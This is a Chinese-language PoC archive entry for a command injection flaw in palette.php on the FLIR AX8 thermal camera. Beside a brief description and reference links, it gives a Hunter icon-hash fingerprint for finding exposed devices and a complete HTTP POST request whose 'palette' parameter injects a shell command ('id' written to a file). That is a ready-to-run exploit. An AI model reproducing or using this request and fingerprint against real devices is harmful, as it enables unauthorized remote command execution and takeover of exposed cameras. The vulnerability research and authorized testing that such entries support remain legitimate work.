---
title: FLIR-AX8热成像仪palette.php存在远程命令执行漏洞
cve: ''
severity: 严重
type: 命令注入
vendor: ''
product: FLIR-AX8热成像仪
published: '2024-10-08'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8283.html
biupoc_url: https://poc.biu.life/ti/Z9A0CjafGfR5vOiBs8yODFzaGGxg9X4dM-mgLbbqr_TCOEztKnqgKupzsOkkh82Krop-HNs4aZgbVKDnD51cqXOXjaTZkN9gRk8PL4dq14YMb-t2hFHMrg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/FLIR/FLIR-AX8%E7%83%AD%E6%88%90%E5%83%8F%E4%BB%AApalette.php%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8283.html
- https://nvd.nist.gov/vuln/detail/cve-2022-4364
- https://www.cvedetails.com/cve/CVE-2022-4364/
- https://vulners.com/zeroscience/ZSL-2018-5491
- https://zhongshendoushuizhao.github.io/2018/11/21/FLIR_AX8_Thermal_Camera_RCE/
- https://cn-sec.com/archives/3200908.html
- https://blog.csdn.net/weixin_45790890/article/details/142499975
- https://www.exploit-db.com/exploits/45602
---

# FLIR-AX8热成像仪palette.php存在远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z9A0CjafGfR5vOiBs8yODFzaGGxg9X4dM-mgLbbqr_TCOEztKnqgKupzsOkkh82Krop-HNs4aZgbVKDnD51cqXOXjaTZkN9gRk8PL4dq14YMb-t2hFHMrg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令注入
- **影响产品**：FLIR-AX8热成像仪
- **收录日期**：2024-10-08
- **PoC 状态**：Public

## 描述

美国菲力尔公司（TeledyneFLIR）专注于设计、开发、生产、营销和推广用于增强态势感知力的专业技术。该公司的FLIR-AX8热成像仪palette.php存在远程命令执行漏洞，允许攻击者在目标服务器上执行任意系统命令，可能导致服务器被完全控制、数据泄露或破坏，严重威胁系统安全。

## PoC

```http
# FLIR-AX8热成像仪palette.php存在远程命令执行漏洞



FLIR-AX8热成像仪palette.php存在远程命令执行漏洞，允许攻击者在目标服务器上执行任意系统命令，可能导致服务器被完全控制、数据泄露或破坏，严重威胁系统安全。



## hunter



```javascript

web.icon=="f4370ff0b4763e18159cd7cdf36a4542"

```



## poc



```javascript

POST /palette.php HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/117.0

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Accept-Encoding: gzip, deflate

Connection: close

Cookie: ****

Upgrade-Insecure-Requests: 1

Priority: u=0, i

Content-Type: application/x-www-form-urlencoded

Content-Length: 19



palette=;id>66.txt;

```



![image-20240927202542338](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202409272025400.png)
```

独立文件：[`pocs/2024/2024_flir-ax8热成像仪palette-php存在远程命令执行漏洞.http`](../../pocs/2024/2024_flir-ax8热成像仪palette-php存在远程命令执行漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8283.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/FLIR/FLIR-AX8%E7%83%AD%E6%88%90%E5%83%8F%E4%BB%AApalette.php%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8283.html
- https://nvd.nist.gov/vuln/detail/cve-2022-4364
- https://www.cvedetails.com/cve/CVE-2022-4364/
- https://vulners.com/zeroscience/ZSL-2018-5491
- https://zhongshendoushuizhao.github.io/2018/11/21/FLIR_AX8_Thermal_Camera_RCE/
- https://cn-sec.com/archives/3200908.html
- https://blog.csdn.net/weixin_45790890/article/details/142499975
- https://www.exploit-db.com/exploits/45602
